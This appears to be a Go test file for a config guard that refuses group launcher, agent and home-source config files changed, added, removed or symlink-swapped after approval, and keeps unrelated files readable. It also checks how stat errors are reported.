func TestGuardLayersVerifiesGroupLauncherConfigRead(t *testing.T) {
	for _, tc := range []struct {
		name   string
		file   string
		before string
		after  string
	}{
		{"yaml", "config.yaml", "memory: 8G\n", "memory: 4G\n"},
		{"json5", "config.json5", "{memory: \"8G\"}\n", "{memory: \"4G\"}\n"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			writeGroupFile(t, groupDir, tc.file, tc.before)
			projection, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			t.Cleanup(projectguard.Install(nil, nil))
			GuardLayers(GroupGuardLayer(groupDir, projection))

			path := filepath.Join(groupDir, tc.file)
			_, err = projectguard.ReadFile(path, os.ReadFile)
			require.NoError(t, err)

			require.NoError(t, os.WriteFile(path, []byte(tc.after), 0o600))
			_, err = projectguard.ReadFile(path, os.ReadFile)
			require.ErrorIs(t, err, projectguard.ErrNotApproved)
		})
	}
}

func TestGuardLayersRefusesGroupLauncherConfigAddedAfterApproval(t *testing.T) {
	for _, tc := range []struct {
		name    string
		file    string
		content string
	}{
		{name: "yaml", file: "config.yaml", content: "memory: 8G\n"},
		{name: "json5", file: "config.json5", content: "{memory: \"8G\"}\n"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP=1\n")
			projection, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			t.Cleanup(projectguard.Install(nil, nil))
			GuardLayers(GroupGuardLayer(groupDir, projection))

			configPath := filepath.Join(groupDir, tc.file)
			writeGroupFile(t, groupDir, tc.file, tc.content)
			_, err = projectguard.ReadFile(configPath, os.ReadFile)
			require.ErrorIs(t, err, projectguard.ErrNotApproved)
		})
	}
}

func TestGuardLayersRefusesRemovedGroupLauncherConfig(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "memory: 8G\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	configPath := filepath.Join(groupDir, "config.yaml")
	require.NoError(t, os.Remove(configPath))
	err = projectguard.Missing(configPath)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

func TestGuardLayersKeepsUnrelatedSharedGroupFileReadable(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "memory: 8G\n")
	writeGroupFile(t, groupDir, "unrelated.txt", "not a group input\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	data, err := projectguard.ReadFile(filepath.Join(groupDir, "unrelated.txt"), os.ReadFile)
	require.NoError(t, err)
	require.Equal(t, "not a group input\n", string(data))
}

// TestGuardLayersKeepsAGroupInputSymlinkedToADirectoryExactFileScoped pins the
// exact-file scoping of group inputs: an env file that links to a dotfiles
// directory must guard only that one path, not the whole target directory, so
// an unrelated file in it stays readable and does not become a violation.
func TestGuardLayersKeepsAGroupInputSymlinkedToADirectoryExactFileScoped(t *testing.T) {
	base := t.TempDir()
	groupDir := filepath.Join(base, "group", configpaths.ProjectConfigDir)
	dotfiles := filepath.Join(base, "dotfiles")
	writeGroupFile(t, dotfiles, "config.yaml", "memory: 8G\n")
	require.NoError(t, os.MkdirAll(groupDir, 0o750))
	require.NoError(t, os.Symlink(dotfiles, filepath.Join(groupDir, configpaths.EnvFileName)))
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	unrelated := filepath.Join(dotfiles, "config.yaml")
	data, err := projectguard.ReadFile(unrelated, os.ReadFile)
	require.NoError(t, err)
	require.Equal(t, "memory: 8G\n", string(data))
	require.NoError(t, projectguard.Violation())
}

func TestGuardLayersVerifiesGroupAgentConfigReads(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(
		t,
		filepath.Join(groupDir, "opencode2"),
		"snippet.json",
		`{"model":"x"}`+"\n",
	)
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	path := filepath.Join(groupDir, "opencode2", "snippet.json")
	data, err := projectguard.ReadFile(path, os.ReadFile)
	require.NoError(t, err)
	require.JSONEq(t, `{"model":"x"}`, string(data))

	require.NoError(t, os.WriteFile(path, []byte(`{"model":"y"}`+"\n"), 0o600))
	_, err = projectguard.ReadFile(path, os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

func TestGuardLayersRefusesGroupAgentConfigFileAddedAfterApproval(t *testing.T) {
	for _, tc := range []struct {
		name string
		dir  string
		file string
	}{
		{name: "existing agent dir", dir: "opencode2", file: "new.json"},
		{name: "absent agent dir", dir: "codex", file: "notes.md"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
			writeGroupFile(
				t,
				filepath.Join(groupDir, "opencode2"),
				"snippet.json",
				`{"model":"x"}`+"\n",
			)
			projection, err := ComputeGroup(groupDir, "")
			require.NoError(t, err)
			t.Cleanup(projectguard.Install(nil, nil))
			GuardLayers(GroupGuardLayer(groupDir, projection))

			added := filepath.Join(groupDir, tc.dir, tc.file)
			writeFile(t, added, "planted\n")
			_, err = projectguard.ReadFile(added, os.ReadFile)
			require.ErrorIs(t, err, projectguard.ErrNotApproved)
		})
	}
}

func TestGuardLayersRefusesRemovedGroupAgentConfigFile(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(
		t,
		filepath.Join(groupDir, "opencode2"),
		"snippet.json",
		`{"model":"x"}`+"\n",
	)
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	path := filepath.Join(groupDir, "opencode2", "snippet.json")
	require.NoError(t, os.Remove(path))
	err = projectguard.Missing(path)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

func TestGuardLayersKeepsUnrelatedSharedGroupFilesReadable(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "memory: 8G\n")
	writeGroupFile(
		t,
		filepath.Join(groupDir, "opencode2"),
		"snippet.json",
		`{"model":"x"}`+"\n",
	)
	writeGroupFile(t, groupDir, "notes.txt", "group notes\n")
	writeGroupFile(t, filepath.Join(groupDir, "not-an-agent"), "notes.txt", "other notes\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	for _, rel := range []string{"notes.txt", filepath.Join("not-an-agent", "notes.txt")} {
		data, err := projectguard.ReadFile(filepath.Join(groupDir, rel), os.ReadFile)
		require.NoError(t, err)
		require.NotEmpty(t, data)
	}
}

// TestGuardLayersGuardsRawGroupDirs pins the legacy GroupDirs field: an empty
// entry is ignored and a non-empty one still guards its directory identity.
func TestGuardLayersGuardsRawGroupDirs(t *testing.T) {
	base := t.TempDir()
	groupDir := filepath.Join(base, "group", configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, configpaths.EnvFileName, "GROUP=1\n")
	other := filepath.Join(base, "other")
	writeGroupFile(t, other, configpaths.EnvFileName, "GROUP=1\n")
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GuardLayer{
		Projection:     Projection{},
		Roots:          nil,
		ExactFileRoots: nil,
		GroupDirs:      []string{"", groupDir},
		GroupLocations: nil,
	})
	require.NoError(t, os.RemoveAll(groupDir))
	require.NoError(t, os.Symlink(other, groupDir))

	err := projectguard.Missing(filepath.Join(groupDir, configpaths.EnvFileName))
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

// TestGuardLayersPreservesEveryExactFileRoot pins that all non-empty exact-file
// roots reach the guard.
func TestGuardLayersPreservesEveryExactFileRoot(t *testing.T) {
	t.Chdir(t.TempDir())
	base := t.TempDir()
	writeGroupFile(t, base, "first", "A=1\n")
	writeGroupFile(t, base, "second", "B=2\n")
	first := filepath.Join(base, "first")
	second := filepath.Join(base, "second")
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GuardLayer{
		Projection:     Projection{},
		Roots:          nil,
		ExactFileRoots: []string{"", first, second},
		GroupDirs:      nil,
		GroupLocations: nil,
	})

	for _, path := range []string{first, second} {
		if _, err := projectguard.ReadFile(path, os.ReadFile); !errors.Is(err, projectguard.ErrNotApproved) {
			t.Errorf("ReadFile(%s) = %v, want ErrNotApproved under its exact-file root", path, err)
		}
	}
}

func TestGuardLayersVerifiesGroupHomeSourceReads(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "home:\n  .rc: {source: rc}\n")
	source := filepath.Join(groupDir, "rc")
	writeGroupFile(t, groupDir, "rc", "approved\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	data, err := projectguard.ReadFile(source, os.ReadFile)
	require.NoError(t, err)
	require.Equal(t, "approved\n", string(data))

	require.NoError(t, os.WriteFile(source, []byte("changed\n"), 0o600))
	_, err = projectguard.ReadFile(source, os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

func TestGuardLayersRefusesGroupHomeSourceAddedAfterApproval(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "home:\n  .rc: {source: rc}\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	added := filepath.Join(groupDir, "rc")
	writeFile(t, added, "planted\n")
	_, err = projectguard.ReadFile(added, os.ReadFile)
	require.Error(t, err)
	require.ErrorIs(t, err, fs.ErrNotExist)
	require.NoError(t, projectguard.Missing(added))
	_, err = projectguard.ReadFile(added, os.ReadFile)
	require.ErrorIs(t, err, fs.ErrNotExist)
}

func TestGuardLayersRefusesRemovedGroupHomeSource(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "home:\n  .rc: {source: rc}\n")
	source := filepath.Join(groupDir, "rc")
	writeGroupFile(t, groupDir, "rc", "approved\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	require.NoError(t, os.Remove(source))
	err = projectguard.Missing(source)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

func TestGuardLayersRefusesWorkspaceGroupHomeSourceChange(t *testing.T) {
	workspaceRoot := t.TempDir()
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	workspaceSource := filepath.Join(workspaceRoot, "ws.sh")
	writeFile(t, workspaceSource, "approved\n")
	writeGroupFile(
		t,
		groupDir,
		"config.yaml",
		"home:\n  .ws: {source: \""+workspaceSource+"\"}\n",
	)
	projection, err := ComputeGroup(groupDir, workspaceRoot)
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	_, err = projectguard.ReadFile(workspaceSource, os.ReadFile)
	require.NoError(t, err)

	writeFile(t, workspaceSource, "changed\n")
	_, err = projectguard.ReadFile(workspaceSource, os.ReadFile)
	require.ErrorIs(t, err, projectguard.ErrNotApproved)
}

func TestGuardLayersKeepsUnrelatedSharedGroupFilesReadableWithHome(t *testing.T) {
	groupDir := filepath.Join(t.TempDir(), configpaths.ProjectConfigDir)
	writeGroupFile(t, groupDir, "config.yaml", "home:\n  .rc: {source: rc}\n")
	writeGroupFile(t, groupDir, "rc", "home source\n")
	writeGroupFile(t, groupDir, "notes.txt", "group notes\n")
	writeGroupFile(t, filepath.Join(groupDir, "not-an-agent"), "notes.txt", "other notes\n")
	projection, err := ComputeGroup(groupDir, "")
	require.NoError(t, err)
	t.Cleanup(projectguard.Install(nil, nil))
	GuardLayers(GroupGuardLayer(groupDir, projection))

	for _, rel := range []string{"rc", "notes.txt", filepath.Join("not-an-agent", "notes.txt")} {
		data, err := projectguard.ReadFile(filepath.Join(groupDir, rel), os.ReadFile)
		require.NoError(t, err)
		require.NotEmpty(t, data)
	}
}

// TestReadParsedFileReportsStatErrors pins that a stat failure other than
// absence is returned and never reported as a parsed (found) input.
func TestReadParsedFileReportsStatErrors(t *testing.T) {
	dir := t.TempDir()
	file := filepath.Join(dir, "not-a-dir")
	writeFile(t, file, "content\n")
	collector := inputCollector{
		byKey: map[string]Input{},
		reads: map[string]projectguard.Approval{},
	}

	data, found, err := collector.readParsedFile(filepath.Join(file, "config.yaml"))

	if data != nil || found || !errors.Is(err, syscall.ENOTDIR) {
		t.Fatalf("readParsedFile = (%v, %t, %v), want nil, false, ENOTDIR", data, found, err)
	}
}

// TestIsRegularFileReturnsStatErrors pins that stat failures other than absence
// are errors rather than a non-regular file.
func TestIsRegularFileReturnsStatErrors(t *testing.T) {
	dir := t.TempDir()
	file := filepath.Join(dir, "not-a-dir")
	writeFile(t, file, "content\n")

	regular, err := isRegularFile(filepath.Join(file, "config.yaml"))

	if regular || !errors.Is(err, syscall.ENOTDIR) {
		t.Fatalf("isRegularFile = (%t, %v), want false, ENOTDIR", regular, err)
	}
}
